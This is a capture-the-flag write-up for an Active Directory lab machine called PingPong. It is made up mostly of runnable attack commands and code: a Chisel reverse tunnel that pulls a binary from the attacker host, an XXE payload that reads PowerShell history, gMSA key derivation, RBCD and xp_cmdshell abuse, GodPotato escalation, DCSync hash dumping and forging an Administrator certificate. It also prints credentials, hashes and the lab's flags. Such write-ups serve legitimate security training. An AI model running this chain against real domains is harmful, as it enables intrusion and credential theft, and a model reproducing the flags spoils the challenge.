# HTB PingPong — Insane Windows write-up

Target: 10.129.245.56
Domains: ping.htb (DC1) and hidden forest pong.htb (DC2, 192.168.2.2)
Flags captured:

- User: bf6918e91e82ea4ea87f20a62b3fe94b
- Root: 0eef907d0b8d2077cd03ab7331862b52

The path was: use the existing c.roberts foothold on DC1 to pivot into PONG, change the scope of gMSA Managers so it accepts the foreign c.roberts SID, retrieve Pong_gMSA$’s managed password, and use its ticket to access DC1’s restricted JEA endpoint. The PowerShell history there disclosed c.carlssen’s credentials. On DC2, RBCD to MSSQL and GodPotato produced local Administrator access, which enabled DCSync for R.Martinelli. That account’s CA template rights then led to an Administrator certificate for PING. This chain matches the documented PingPong route; the steps below were executed against the target. PingPong walkthrough (https://logandawson.com/writeups/season10/pingpong/)

## 1. Kerberos and pivot setup

DC1’s clock was eight hours ahead of the attack host, so Kerberos commands were run with faketime '+8 hours'.

Add the domain names to /etc/hosts:

10.129.245.56   ping.htb dc1.ping.htb DC1
192.168.2.2     dc2.pong.htb dc2

Create /tmp/krb5-pingpong.conf:

[libdefaults]
  default_realm = PING.HTB
  dns_lookup_kdc = false
  rdns = false
  dns_canonicalize_hostname = false
  udp_preference_limit = 1

[realms]
  PING.HTB = {
    kdc = 10.129.245.56:88
  }
  PONG.HTB = {
    kdc = 192.168.2.2:88
  }

[domain_realm]
  .ping.htb = PING.HTB
  ping.htb = PING.HTB
  .pong.htb = PONG.HTB
  pong.htb = PONG.HTB

[capaths]
  PING.HTB = { PONG.HTB = . }
  PONG.HTB = { PING.HTB = . }

Create /tmp/proxychains-pong.conf:

strict_chain
quiet_mode
proxy_dns
tcp_read_time_out 15000
tcp_connect_time_out 8000
[ProxyList]
socks5 127.0.0.1 1080

Start Chisel and an HTTP server on the attack host:

/tmp/chisel-linux server --reverse --port 8001
python3 -m http.server 8000 --directory /tmp

Use the attack host’s current tun0 address for LHOST. From the existing c.roberts Evil-WinRM session on DC1, transfer and start the Windows client:

Invoke-WebRequest -UseBasicParsing `
  http://LHOST:8000/chisel-windows.exe `
  -OutFile C:\Windows\Temp\chisel.exe

Start-Process -FilePath C:\Windows\Temp\chisel.exe `
  -ArgumentList 'client LHOST:8001 R:1080:socks' `
  -WindowStyle Hidden

The Chisel server reported the reverse SOCKS listener on 127.0.0.1:1080. A TCP connection through that listener to DC2’s SMB port confirmed the pivot.

The existing DC1 foothold used the PKINIT cache:

KRB5_CONFIG=/tmp/krb5-ping.conf \
KRB5CCNAME=/root/htb/cohort/c.roberts.ccache \
faketime '+8 hours' \
evil-winrm -i dc1.ping.htb -r ping.htb -u c.roberts

## 2. Add c.roberts to PONG’s gMSA Managers

A fresh PING TGT was needed after the membership change so the new group membership would be represented in the ticket’s PAC. The known assumed-breach password was AssumedBreach123:

printf 'AssumedBreach123\n' |
faketime '+8 hours' env \
  KRB5_CONFIG=/tmp/krb5-pingpong.conf \
  KRB5CCNAME=/tmp/c.roberts-fresh.ccache \
  kinit c.roberts@PING.HTB

Obtain the PONG LDAP service ticket through the tunnel:

faketime '+8 hours' env \
  KRB5_CONFIG=/tmp/krb5-pingpong.conf \
  KRB5CCNAME=/tmp/c.roberts-fresh.ccache \
  proxychains4 -q -f /tmp/proxychains-pong.conf \
  kvno ldap/dc2.pong.htb@PONG.HTB

The group was initially a Global security group. Since the group was owned by PING’s IT group and c.roberts belongs to IT, grant c.roberts GenericAll on it, then change its scope from Global to Universal and then Domain Local. The two-step scope change allows it to contain a foreign-forest SID.

faketime '+8 hours' env \
  KRB5_CONFIG=/tmp/krb5-pingpong.conf \
  KRB5CCNAME=/tmp/c.roberts-fresh.ccache \
  proxychains4 -q -f /tmp/proxychains-pong.conf \
  bloodyAD -d pong.htb -u c.roberts \
  -k ccache=/tmp/c.roberts-fresh.ccache kdcc=192.168.2.2 realmc=PONG.HTB \
  -H dc2.pong.htb -i 192.168.2.2 \
  add genericAll \
  'CN=gMSA Managers,CN=Users,DC=pong,DC=htb' \
  'S-1-5-21-750635624-2058721901-1932338391-2617'

faketime '+8 hours' env \
  KRB5_CONFIG=/tmp/krb5-pingpong.conf \
  KRB5CCNAME=/tmp/c.roberts-fresh.ccache \
  proxychains4 -q -f /tmp/proxychains-pong.conf \
  bloodyAD -d pong.htb -u c.roberts \
  -k ccache=/tmp/c.roberts-fresh.ccache kdcc=192.168.2.2 realmc=PONG.HTB \
  -H dc2.pong.htb -i 192.168.2.2 \
  set object 'CN=gMSA Managers,CN=Users,DC=pong,DC=htb' \
  groupType --raw -v -2147483640

faketime '+8 hours' env \
  KRB5_CONFIG=/tmp/krb5-pingpong.conf \
  KRB5CCNAME=/tmp/c.roberts-fresh.ccache \
  proxychains4 -q -f /tmp/proxychains-pong.conf \
  bloodyAD -d pong.htb -u c.roberts \
  -k ccache=/tmp/c.roberts-fresh.ccache kdcc=192.168.2.2 realmc=PONG.HTB \
  -H dc2.pong.htb -i 192.168.2.2 \
  set object 'CN=gMSA Managers,CN=Users,DC=pong,DC=htb' \
  groupType --raw -v -2147483644

Add the PING SID for c.roberts:

faketime '+8 hours' env \
  KRB5_CONFIG=/tmp/krb5-pingpong.conf \
  KRB5CCNAME=/tmp/c.roberts-fresh.ccache \
  proxychains4 -q -f /tmp/proxychains-pong.conf \
  bloodyAD -d pong.htb -u c.roberts \
  -k ccache=/tmp/c.roberts-fresh.ccache kdcc=192.168.2.2 realmc=PONG.HTB \
  -H dc2.pong.htb -i 192.168.2.2 \
  add groupMember 'CN=gMSA Managers,CN=Users,DC=pong,DC=htb' \
  'S-1-5-21-750635624-2058721901-1932338391-2617'

Mint another fresh TGT after changing membership, then request the PONG LDAP ticket:

printf 'AssumedBreach123\n' |
faketime '+8 hours' env \
  KRB5_CONFIG=/tmp/krb5-ping.conf \
  KRB5CCNAME=/tmp/c.roberts-after-group.ccache \
  kinit c.roberts@PING.HTB

faketime '+8 hours' env \
  KRB5_CONFIG=/tmp/krb5-pingpong.conf \
  KRB5CCNAME=/tmp/c.roberts-after-group.ccache \
  proxychains4 -q -f /tmp/proxychains-pong.conf \
  kvno ldap/dc2.pong.htb@PONG.HTB

## 3. Read Pong_gMSA$ and derive its AES key

Retrieve the managed-password attribute with bloodyAD:

faketime '+8 hours' env \
  KRB5_CONFIG=/tmp/krb5-pingpong.conf \
  KRB5CCNAME=/tmp/c.roberts-after-group.ccache \
  proxychains4 -q -f /tmp/proxychains-pong.conf \
  bloodyAD -d pong.htb -u c.roberts \
  -k ccache=/tmp/c.roberts-after-group.ccache kdcc=192.168.2.2 realmc=PONG.HTB \
  -H dc2.pong.htb -i 192.168.2.2 \
  get object 'CN=Pong_gMSA,CN=Managed Service Accounts,DC=pong,DC=htb' \
  --attr msDS-ManagedPassword

The output included the gMSA NT hash and a B64ENCODED current password. PONG had RC4 disabled, so the AES256 key was needed. Derive it from the returned base64 password and the computer-account salt. Microsoft documents the computer-account salt format in MS-KILE (https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-kile/7a7b081d-c0c6-46f4-acbf-a439664270b8).

import base64
from kerbad.protocol.encryption import Enctype, string_to_key

b64_password = "PASTE_B64ENCODED_VALUE_HERE"
password_bytes = base64.b64decode(b64_password)

if password_bytes.endswith(b"\x00\x00"):
    password_bytes = password_bytes[:-2]

password = password_bytes.decode("utf-16le", "replace")
salt = "PONG.HTBhostpong_gmsa.pong.htb"

aes256 = string_to_key(
    Enctype.AES256,
    password,
    salt.encode(),
).contents.hex()

print(aes256)

The derived key for this run was:

056576eb8c44f358953e84546f1fc05c3fe52f340df094e2f96b04990d4657bb

Use it to obtain a TGT for Pong_gMSA$:

faketime '+8 hours' proxychains4 -q -f /tmp/proxychains-pong.conf \
  /tmp/certipy-venv/bin/getTGT.py \
  -aesKey 056576eb8c44f358953e84546f1fc05c3fe52f340df094e2f96b04990d4657bb \
  -dc-ip 192.168.2.2 'pong.htb/Pong_gMSA$'

The resulting cache was Pong_gMSA$.ccache. Request the cross-realm HTTP ticket for DC1:

faketime '+8 hours' env \
  KRB5_CONFIG=/tmp/krb5-pingpong.conf \
  KRB5CCNAME='/tmp/Pong_gMSA$.ccache' \
  proxychains4 -q -f /tmp/proxychains-pong.conf \
  kvno HTTP/dc1.ping.htb@PING.HTB

## 4. Use JEA’s restricted endpoint to read the PowerShell history

The JEA endpoint on DC1 is named restricted. Its constrained session allowed XmlDocument construction, and its XML resolver read a local file through an external entity.

Install pypsrp, gssapi, and krb5 if they are not already available in the Python environment:

pip install pypsrp gssapi krb5

Run this script with the gMSA ccache:

from pypsrp.powershell import PowerShell, RunspacePool
from pypsrp.wsman import WSMan

script = r'''$xml = @'
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY exfil SYSTEM "file:///C:/Users/Pong_gMSA$/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt">
]>
<root>&exfil;</root>
'@
$x = [System.Xml.XmlDocument]::new()
$x.LoadXml($xml)
$x.DocumentElement.InnerText'''

wsman = WSMan(
    "dc1.ping.htb",
    auth="kerberos",
    cert_validation=False,
    ssl=False,
    port=5985,
)

with wsman, RunspacePool(wsman, configuration_name="restricted") as pool:
    ps = PowerShell(pool)
    ps.add_script(script)
    print("\n".join(str(o) for o in ps.invoke()))

The history contained the credential construction for:

c.carlssen : A()DUJ!@414

## 5. Get the user flag on DC2

Request a TGT for c.carlssen through the SOCKS pivot:

cd /tmp
faketime '+8 hours' proxychains4 -q -f /tmp/proxychains-pong.conf \
  /tmp/certipy-venv/bin/getTGT.py \
  -dc-ip 192.168.2.2 \
  'pong.htb/c.carlssen:A()DUJ!@414'

Get the WinRM service ticket, then connect to DC2:

faketime '+8 hours' env \
  KRB5_CONFIG=/tmp/krb5-pingpong.conf \
  KRB5CCNAME=/tmp/c.carlssen.ccache \
  proxychains4 -q -f /tmp/proxychains-pong.conf \
  kvno HTTP/dc2.pong.htb@PONG.HTB

faketime '+8 hours' env \
  KRB5_CONFIG=/tmp/krb5-pingpong.conf \
  KRB5CCNAME=/tmp/c.carlssen.ccache \
  proxychains4 -q -f /tmp/proxychains-pong.conf \
  evil-winrm -i dc2.pong.htb -r pong.htb -u c.carlssen

From the shell:

type C:\Users\C.Carlssen\Desktop\user.txt

User flag: bf6918e91e82ea4ea87f20a62b3fe94b

## 6. RBCD, MSSQL, and local Administrator on DC2

As c.carlssen, configure RBCD on svc_sql so Pong_gMSA$ can act on its behalf:

faketime '+8 hours' env \
  KRB5_CONFIG=/tmp/krb5-pingpong.conf \
  KRB5CCNAME=/tmp/c.carlssen.ccache \
  proxychains4 -q -f /tmp/proxychains-pong.conf \
  bloodyAD -d pong.htb -u c.carlssen \
  -k ccache=/tmp/c.carlssen.ccache \
  -H dc2.pong.htb -i 192.168.2.2 \
  add rbcd svc_sql 'Pong_gMSA$'

Use S4U to request a ticket for MSSQL as c.adam:

faketime '+8 hours' env \
  KRB5_CONFIG=/tmp/krb5-pingpong.conf \
  KRB5CCNAME=/tmp/pong_gmsa.ccache \
  proxychains4 -q -f /tmp/proxychains-pong.conf \
  /tmp/certipy-venv/bin/getST.py \
  -spn mssqlsvc/dc2.pong.htb \
  -impersonate c.adam -k -no-pass \
  'pong.htb/Pong_gMSA$'

Connect to MSSQL with the resulting impersonation cache:

faketime '+8 hours' env \
  KRB5_CONFIG=/tmp/krb5-pingpong.conf \
  KRB5CCNAME='/tmp/c.adam@mssqlsvc_dc2.pong.htb@PONG.HTB.ccache' \
  proxychains4 -q -f /tmp/proxychains-pong.conf \
  /tmp/certipy-venv/bin/mssqlclient.py \
  -k -no-pass -windows-auth -dc-ip 192.168.2.2 \
  'pong.htb/c.adam@dc2.pong.htb'

c.adam was a SQL sysadmin. Enable xp_cmdshell and confirm it runs as svc_sql:

EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
EXEC xp_cmdshell 'whoami';

The result was pong\svc_sql.

Download the official GodPotato NET4 binary (https://github.com/BeichenDream/GodPotato/releases/latest/download/GodPotato-NET4.exe). Upload it through the c.carlssen Evil-WinRM session:

upload /tmp/GodPotato-NET4.exe

Then, from the remote PowerShell session:

Copy-Item `
  C:\Users\C.Carlssen\Documents\GodPotato-NET4.exe `
  C:\Windows\Temp\GodPotato.exe

icacls C:\Windows\Temp\GodPotato.exe /grant Everyone:RX

Run GodPotato through MSSQL to add c.carlssen to DC2’s local Administrators:

EXEC xp_cmdshell 'C:\Windows\Temp\GodPotato.exe -cmd "C:\Windows\System32\cmd.exe /c net localgroup Administrators pong\c.carlssen /add"';

The command completed successfully.

## 7. DCSync R.Martinelli

Use c.carlssen’s cache to DCSync the PONG account:

faketime '+8 hours' env \
  KRB5_CONFIG=/tmp/krb5-pingpong.conf \
  KRB5CCNAME=/tmp/c.carlssen.ccache \
  proxychains4 -q -f /tmp/proxychains-pong.conf \
  /tmp/certipy-venv/bin/secretsdump.py \
  -k -no-pass -dc-ip 192.168.2.2 \
  -just-dc-user R.Martinelli \
  'pong.htb/c.carlssen@dc2.pong.htb'

The dump returned:

R.Martinelli NT hash:
d60fc26a0569b953a5cebd1392232630

R.Martinelli AES256:
61e48d17cfe9507a3095dfb84b218a4b803aa0984b123e432bc2a40fc5f7fe98

Get R.Martinelli’s TGT and request the LDAP service ticket for DC1:

cd /tmp
faketime '+8 hours' proxychains4 -q -f /tmp/proxychains-pong.conf \
  /tmp/certipy-venv/bin/getTGT.py \
  -aesKey 61e48d17cfe9507a3095dfb84b218a4b803aa0984b123e432bc2a40fc5f7fe98 \
  -dc-ip 192.168.2.2 'pong.htb/R.Martinelli'

faketime '+8 hours' env \
  KRB5_CONFIG=/tmp/krb5-pingpong.conf \
  KRB5CCNAME=/tmp/R.Martinelli.ccache \
  proxychains4 -q -f /tmp/proxychains-pong.conf \
  kvno ldap/dc1.ping.htb@PING.HTB

## 8. Change the SmartcardAuthentication template

R.Martinelli is represented in PING’s CA Managers group. The SmartcardAuthentication template was published on ping-DC1-CA; its ACL let CA Managers modify it.

The cross-realm Certipy request attempt returned KDC_ERR_WRONG_REALM, so the template changes were made with bloodyAD using the PONG credential and the PING LDAP service ticket. For the target DC, set kdc to PONG’s KDC and kdcc to PING’s DC:

faketime '+8 hours' env \
  KRB5_CONFIG=/tmp/krb5-pingpong.conf \
  KRB5CCNAME=/tmp/R.Martinelli.ccache \
  bloodyAD -d pong.htb -u R.Martinelli \
  -k ccache=/tmp/R.Martinelli.ccache \
     kdc=192.168.2.2 kdcc=10.129.245.56 realmc=PING.HTB \
  -H dc1.ping.htb -i 10.129.245.56 \
  set object \
  'CN=SmartcardAuthentication,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ping,DC=htb' \
  msPKI-Certificate-Name-Flag --raw -v 1

Clear the enrollment flags:

faketime '+8 hours' env \
  KRB5_CONFIG=/tmp/krb5-pingpong.conf \
  KRB5CCNAME=/tmp/R.Martinelli.ccache \
  bloodyAD -d pong.htb -u R.Martinelli \
  -k ccache=/tmp/R.Martinelli.ccache \
     kdc=192.168.2.2 kdcc=10.129.245.56 realmc=PING.HTB \
  -H dc1.ping.htb -i 10.129.245.56 \
  set object \
  'CN=SmartcardAuthentication,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ping,DC=htb' \
  msPKI-Enrollment-Flag --raw -v 0

Grant c.roberts GenericAll on the template so the enrollment request can use the existing PING TGT:

faketime '+8 hours' env \
  KRB5_CONFIG=/tmp/krb5-pingpong.conf \
  KRB5CCNAME=/tmp/R.Martinelli.ccache \
  bloodyAD -d pong.htb -u R.Martinelli \
  -k ccache=/tmp/R.Martinelli.ccache \
     kdc=192.168.2.2 kdcc=10.129.245.56 realmc=PING.HTB \
  -H dc1.ping.htb -i 10.129.245.56 \
  add genericAll \
  'CN=SmartcardAuthentication,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ping,DC=htb' \
  'S-1-5-21-750635624-2058721901-1932338391-2617'

## 9. Request an Administrator certificate and capture root

Request the certificate as c.roberts, claiming Administrator@ping.htb and embedding the Administrator SID:

faketime '+8 hours' env \
  KRB5_CONFIG=/tmp/krb5-ping.conf \
  KRB5CCNAME=/root/htb/cohort/c.roberts.ccache \
  /tmp/certipy-venv/bin/certipy req \
  -u c.roberts@ping.htb -k -no-pass \
  -dc-ip 10.129.245.56 \
  -dc-host dc1.ping.htb \
  -target dc1.ping.htb \
  -target-ip 10.129.245.56 \
  -ca ping-DC1-CA \
  -template SmartcardAuthentication \
  -upn Administrator@ping.htb \
  -sid S-1-5-21-750635624-2058721901-1932338391-500 \
  -out administrator.pfx

-target-ip was essential. Without it, Certipy tried dynamic endpoint mapping and timed out while resolving the CA endpoint. With the target IP set, the request succeeded and returned a certificate mapped to the Administrator SID.

Authenticate with the certificate:

cd /tmp
faketime '+8 hours' env KRB5_CONFIG=/tmp/krb5-ping.conf \
  /tmp/certipy-venv/bin/certipy auth \
  -pfx /path/to/administrator.pfx \
  -dc-ip 10.129.245.56 \
  -domain ping.htb \
  -username Administrator

Use the resulting Administrator cache to connect to DC1:

KRB5_CONFIG=/tmp/krb5-ping.conf \
KRB5CCNAME=/tmp/administrator.ccache \
faketime '+8 hours' \
evil-winrm -i dc1.ping.htb -r ping.htb -u Administrator

Read the root flag:

type C:\Users\Administrator\Desktop\root.txt

Root flag: 0eef907d0b8d2077cd03ab7331862b52

The attack-side Chisel and HTTP servers were stopped after the solve. The AD group/template changes, DC2 local Administrators membership, and xp_cmdshell setting were left in place.
